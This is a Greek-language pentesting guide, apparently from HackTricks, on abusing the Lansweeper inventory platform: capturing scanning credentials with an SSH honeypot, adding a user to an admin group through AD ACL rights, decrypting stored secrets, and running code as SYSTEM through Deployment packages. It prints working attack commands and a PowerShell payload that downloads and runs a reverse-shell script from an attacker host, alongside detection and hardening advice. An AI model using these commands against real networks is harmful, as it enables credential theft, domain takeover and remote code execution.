# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Κατάχρηση του Lansweeper: Υποκλοπή διαπιστευτηρίων, αποκρυπτογράφηση μυστικών και RCE μέσω Deployment

{{#include ../../banners/hacktricks-training.md}}

Το Lansweeper είναι μια πλατφόρμα εντοπισμού και απογραφής στοιχείων IT, η οποία συνήθως εγκαθίσταται σε Windows και ενσωματώνεται με το Active Directory. Τα διαπιστευτήρια που έχουν ρυθμιστεί στο Lansweeper χρησιμοποιούνται από τις μηχανές σάρωσής του για έλεγχο ταυτότητας σε στοιχεία μέσω πρωτοκόλλων όπως SSH, SMB/WMI και WinRM. Οι εσφαλμένες ρυθμίσεις συχνά επιτρέπουν:

- Υποκλοπή διαπιστευτηρίων με ανακατεύθυνση ενός στόχου σάρωσης σε έναν ελεγχόμενο από τον εισβολέα υπολογιστή (honeypot)
- Κατάχρηση δικαιωμάτων ACL του AD που εκτίθενται από ομάδες σχετικές με το Lansweeper, για απόκτηση απομακρυσμένης πρόσβασης
- Αποκρυπτογράφηση στον υπολογιστή-στόχο μυστικών που έχουν ρυθμιστεί στο Lansweeper (συμβολοσειρές σύνδεσης και αποθηκευμένα διαπιστευτήρια σάρωσης)
- Εκτέλεση κώδικα σε διαχειριζόμενα τελικά σημεία μέσω της λειτουργίας Deployment (συχνά με δικαιώματα SYSTEM)

Αυτή η σελίδα συνοψίζει πρακτικές ροές εργασίας και εντολές εισβολέων για την κατάχρηση αυτών των συμπεριφορών κατά τη διάρκεια δοκιμών ασφαλείας.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Υποκλοπή διαπιστευτηρίων σάρωσης μέσω honeypot (παράδειγμα SSH)

Ιδέα: δημιουργήστε έναν στόχο σάρωσης που να παραπέμπει στον υπολογιστή σας και αντιστοιχίστε σε αυτόν υπάρχοντα διαπιστευτήρια σάρωσης. Όταν εκτελεστεί η σάρωση, το Lansweeper θα επιχειρήσει να πραγματοποιήσει έλεγχο ταυτότητας με αυτά τα διαπιστευτήρια και το honeypot σας θα τα συλλέξει.<sup>[[1]](#references)</sup>

Επισκόπηση βημάτων (διαδικτυακό περιβάλλον χρήστη):
- Σάρωση → Στόχοι σάρωσης → Προσθήκη στόχου σάρωσης
  - Τύπος: Εύρος IP (ή μεμονωμένη IP) = η IP του VPN σας
  - Ρυθμίστε τη θύρα SSH σε μια προσβάσιμη τιμή (π.χ. 2022 αν είναι αποκλεισμένη η 22)
  - Απενεργοποιήστε τον προγραμματισμό και σχεδιάστε να την ενεργοποιήσετε χειροκίνητα
- Σάρωση → Διαπιστευτήρια σάρωσης → βεβαιωθείτε ότι υπάρχουν διαπιστευτήρια Linux/SSH· αντιστοιχίστε τα στον νέο στόχο (ενεργοποιήστε τα όλα, αν χρειάζεται)
- Κάντε κλικ στην επιλογή «Σάρωση τώρα» στον στόχο
- Εκτελέστε ένα honeypot SSH και ανακτήστε το όνομα χρήστη/τον κωδικό πρόσβασης που δοκιμάστηκε

Παράδειγμα με το sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Επαληθεύστε τα διαπιστευτήρια που συλλέχθηκαν σε υπηρεσίες του DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Σημειώσεις
- Άλλα πρωτόκολλα δεν είναι ισοδύναμα: ένας ακροατής SMB/WinRM συνήθως λαμβάνει μια πρόκληση-απόκριση NTLM αντί για κωδικό πρόσβασης σε μορφή απλού κειμένου. Η παραβίαση ή η αναμετάδοσή της εξαρτάται από τις προστασίες πρωτοκόλλου που έχουν συμφωνηθεί· δείτε τις [επιθέσεις δηλητηρίασης δικτύου και αναμετάδοσης](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Ο έλεγχος ταυτότητας SSH με κωδικό πρόσβασης είναι συνήθως η απλούστερη περίπτωση όπου ο κωδικός είναι σε μορφή απλού κειμένου.
- Ο έλεγχος ταυτότητας SSH με δημόσιο κλειδί αποκαλύπτει στον διακομιστή το όνομα χρήστη και το αποτύπωμα του δημόσιου κλειδιού, **όχι** το ιδιωτικό κλειδί ή τη φράση πρόσβασής του. Ανακτήστε διαπιστευτήρια που βασίζονται σε κλειδί από τον παραβιασμένο διακομιστή Lansweeper, αντί να περιμένετε να τα αποκαλύψει ένα honeypot.<sup>[[2]](#references)</sup>
- Πολλοί σαρωτές αναγνωρίζονται μέσω διακριτών banner πελάτη (π.χ. RebexSSH) και επιχειρούν αβλαβείς εντολές (uname, whoami κ.λπ.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Η σειρά επιλογής διαπιστευτηρίων έχει σημασία

Σε μια νέα σάρωση, το Lansweeper δοκιμάζει πρώτα ξανά τα διαπιστευτήρια που είχαν επιτυχία τελευταία για αυτό το στοιχείο, έπειτα τα ρητά αντιστοιχισμένα διαπιστευτήρια με τη διαμορφωμένη σειρά τους και, τέλος, τα καθολικά διαπιστευτήρια του ίδιου τύπου. Επομένως, ένα honeypot που αποδέχεται τον πρώτο έλεγχο ταυτότητας με κωδικό πρόσβασης συνήθως δεν θα παρατηρήσει τα επόμενα εφεδρικά διαπιστευτήρια· κατά τη διάρκεια μιας εξουσιοδοτημένης αξιολόγησης διαδρομής διαπιστευτηρίων, καταγράψτε και απορρίψτε τις προσπάθειες, αν ο στόχος είναι να επαληθεύσετε ολόκληρη την ακολουθία εφεδρικών επιλογών.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Κατάχρηση ACL του AD: αποκτήστε απομακρυσμένη πρόσβαση προσθέτοντας τον εαυτό σας σε μια ομάδα διαχειριστών εφαρμογών

Χρησιμοποιήστε το BloodHound για να απαριθμήσετε τα αποτελεσματικά δικαιώματα του παραβιασμένου λογαριασμού. Ένα συνηθισμένο εύρημα είναι μια ομάδα ειδική για σαρωτή ή εφαρμογή (π.χ. «Lansweeper Discovery») που έχει δικαίωμα GenericAll σε μια προνομιούχα ομάδα (π.χ. «Lansweeper Admins»). Αν η προνομιούχα ομάδα είναι επίσης μέλος της ομάδας «Remote Management Users», το WinRM καθίσταται διαθέσιμο μόλις προσθέσουμε τον εαυτό μας.<sup>[[1]](#references)[[5]](#references)</sup>

Παραδείγματα συλλογής:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Εκμεταλλευτείτε το GenericAll στην ομάδα με το BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Στη συνέχεια, αποκτήστε ένα διαδραστικό κέλυφος:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Συμβουλή: Οι λειτουργίες Kerberos είναι ευαίσθητες στον χρόνο. Αν εμφανιστεί το KRB_AP_ERR_SKEW, συγχρονίστε πρώτα με τον DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Αποκρυπτογράφηση των μυστικών που έχει διαμορφώσει το Lansweeper στον υπολογιστή

Στον διακομιστή Lansweeper, ο ιστότοπος ASP.NET συνήθως αποθηκεύει μια κρυπτογραφημένη συμβολοσειρά σύνδεσης και ένα συμμετρικό κλειδί που χρησιμοποιεί η εφαρμογή. Με την κατάλληλη τοπική πρόσβαση, μπορείτε να αποκρυπτογραφήσετε τη συμβολοσειρά σύνδεσης στη βάση δεδομένων και έπειτα να εξαγάγετε τα αποθηκευμένα διαπιστευτήρια σάρωσης.<sup>[[1]](#references)</sup>

Συνήθεις θέσεις:
- Διαμόρφωση web: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Κλειδί εφαρμογής: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Χρησιμοποιήστε το SharpLansweeperDecrypt για να αυτοματοποιήσετε την αποκρυπτογράφηση και την εξαγωγή των αποθηκευμένων διαπιστευτηρίων. Χωρίς ορίσματα, το τρέχον εκτελέσιμο αποκρυπτογραφεί το `web.config`, συνδέεται στη βάση δεδομένων και εξάγει όλα τα διαμορφωμένα διαπιστευτήρια σάρωσης· το `-e` υποστηρίζει επίσης αποκρυπτογράφηση εκτός σύνδεσης/χειροκίνητη, όταν είναι ήδη διαθέσιμα μια κρυπτογραφημένη τιμή και το αρχείο κλειδιού:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Το αναμενόμενο αποτέλεσμα περιλαμβάνει στοιχεία σύνδεσης βάσης δεδομένων και διαπιστευτήρια σάρωσης σε μορφή απλού κειμένου, όπως λογαριασμούς Windows και Linux που χρησιμοποιούνται σε όλο το περιβάλλον. Συχνά διαθέτουν αυξημένα τοπικά δικαιώματα σε υπολογιστές του τομέα:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Χρησιμοποιήστε τα ανακτημένα διαπιστευτήρια σάρωσης Windows για προνομιούχα πρόσβαση:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Ανάπτυξη Lansweeper → RCE ως SYSTEM

Ως μέλος της ομάδας «Lansweeper Admins», το περιβάλλον web χρήστη εμφανίζει τις επιλογές Deployment και Configuration. Στην ενότητα Deployment → Deployment packages, μπορείτε να δημιουργήσετε πακέτα που εκτελούν αυθαίρετες εντολές σε επιλεγμένα στοιχεία. Το Lansweeper χρησιμοποιεί ένα διαπιστευτήριο σάρωσης διαχειριστή για πρόσβαση στο Task Scheduler και στο `C$` του στόχου και, στη συνέχεια, δημιουργεί μια εργασία για την ανάπτυξη. Όταν το πακέτο χρησιμοποιεί τη λειτουργία εκτέλεσης **System Account** , το ωφέλιμο φορτίο εκτελείται ως `NT AUTHORITY\SYSTEM`· οι άλλες λειτουργίες εκτέλεσης μπορούν να χρησιμοποιούν το αντιστοιχισμένο διαπιστευτήριο σάρωσης ή τον τρέχοντα συνδεδεμένο χρήστη, γι’ αυτό επαληθεύστε την επιλεγμένη λειτουργία αντί να υποθέτετε ότι είναι SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Βασικά βήματα:
- Δημιουργήστε ένα νέο πακέτο Deployment που εκτελεί μια μονογραμμική εντολή PowerShell ή cmd (reverse shell, προσθήκη χρήστη κ.λπ.).
- Ορίστε ως στόχο το επιθυμητό στοιχείο (π.χ. τον DC/host όπου εκτελείται το Lansweeper) και κάντε κλικ στο Deploy/Run now.
- Αποκτήστε το shell σας ως SYSTEM.

Παραδείγματα ωφέλιμων φορτίων (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Οι ενέργειες Deployment είναι ιδιαίτερα εμφανείς και αφήνουν αρχεία καταγραφής στο Lansweeper και στα αρχεία καταγραφής συμβάντων των Windows. Χρησιμοποιείτε τις με σύνεση.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Τεχνουργήματα Deployment και δεύτερο σημείο έκθεσης διαπιστευτηρίων

Ο σαρωτής εγγράφει το εκτελέσιμο αρχείο ανάπτυξης στον κατάλογο `C:\Windows\LSDeployment` μέσω του `C$`. Τα αρχεία πακέτων συνήθως διαβάζονται από το `DefaultPackageShare$`, που βρίσκεται πίσω από το `C:\Program Files (x86)\Lansweeper\PackageShare`, ή από ένα κοινόχρηστο στοιχείο πακέτων ειδικό για το εύρος IP. Είναι σημαντικό ότι το Lansweeper τεκμηριώνει πως το διαπιστευτήριο του κοινόχρηστου στοιχείου πακέτων αποθηκεύεται **σε αναστρέψιμα κρυπτογραφημένη μορφή στο μητρώο κάθε υπολογιστή που λαμβάνει μια ανάπτυξη**. Θεωρήστε ένα παραβιασμένο διαχειριζόμενο τελικό σημείο πιθανό σημείο αποκάλυψης για τον λογαριασμό του κοινόχρηστου στοιχείου και εξετάστε τον κατάλογο ανάπτυξης, το ιστορικό προγραμματισμένων εργασιών και τα διαμορφωμένα κοινόχρηστα στοιχεία πακέτων κατά την ανασύνθεση της δραστηριότητας του Lansweeper.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Εντοπισμός και ενίσχυση της ασφάλειας

- Περιορίστε ή καταργήστε τις ανώνυμες απαριθμήσεις SMB. Παρακολουθείτε την κυκλική απαρίθμηση RID και την ασυνήθιστη πρόσβαση στα κοινόχρηστα στοιχεία του Lansweeper.
- Έλεγχοι εξερχόμενης κίνησης: αποκλείστε ή περιορίστε αυστηρά την εξερχόμενη κίνηση SSH/SMB/WinRM από τους κεντρικούς υπολογιστές σαρωτών. Ειδοποιηθείτε για μη τυπικές θύρες (π.χ. 2022) και ασυνήθιστα banner πελατών, όπως το Rebex.
- Προστατέψτε τα `Website\\web.config` και `Key\\Encryption.txt`. Αποθηκεύστε τα μυστικά σε εξωτερικό θησαυροφυλάκιο και αλλάξτε τα όταν εκτεθούν. Εξετάστε το ενδεχόμενο χρήσης λογαριασμών υπηρεσίας με ελάχιστα προνόμια και gMSA, όπου είναι εφικτό.
- Παρακολούθηση AD: ειδοποιηθείτε για αλλαγές σε ομάδες που σχετίζονται με το Lansweeper (π.χ. «Lansweeper Admins», «Remote Management Users») και για αλλαγές ACL που παρέχουν δικαιώματα GenericAll/Write σε συμμετοχή σε προνομιούχες ομάδες.
- Ελέγχετε τις δημιουργίες/αλλαγές/εκτελέσεις πακέτων Deployment και συσχετίζετε νέες απομακρυσμένες προγραμματισμένες εργασίες με εγγραφές στον κατάλογο `C:\Windows\LSDeployment`· ειδοποιηθείτε για πακέτα που εκκινούν τα `cmd.exe`/`powershell.exe` ή πραγματοποιούν μη αναμενόμενες εξερχόμενες συνδέσεις.
- Παραχωρείτε στα διαπιστευτήρια των κοινόχρηστων στοιχείων πακέτων μόνο δικαιώματα **Read & Execute** και μην τα επαναχρησιμοποιείτε ποτέ για διαχείριση. Προτιμήστε την απογραφή μέσω agent όπου είναι πρακτικό: αν όλοι οι υπολογιστές σαρώνονται από agent και η μονάδα deployment δεν χρησιμοποιείται, το Lansweeper δεν απαιτεί αποθηκευμένα διαπιστευτήρια σάρωσης υπολογιστών.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Σχετικά θέματα
- [Απαρίθμηση SMB/LSA/SAMR και κυκλική εναλλαγή RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Έλεγχος ταυτότητας Kerberos και ζητήματα απόκλισης ρολογιού](kerberos-authentication.md)
- [Ανάλυση διαδρομών BloodHound](bloodhound.md)
- [Χρήση WinRM και πλευρική μετακίνηση](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Πηγές
- [1] [HTB: Sweep — Κατάχρηση της σάρωσης Lansweeper, των ACL του AD και των μυστικών για την κατάληψη ενός DC (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (παγίδα SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Δημιουργία και αντιστοίχιση διαπιστευτηρίων σάρωσης — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Απαιτήσεις ανάπτυξης — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
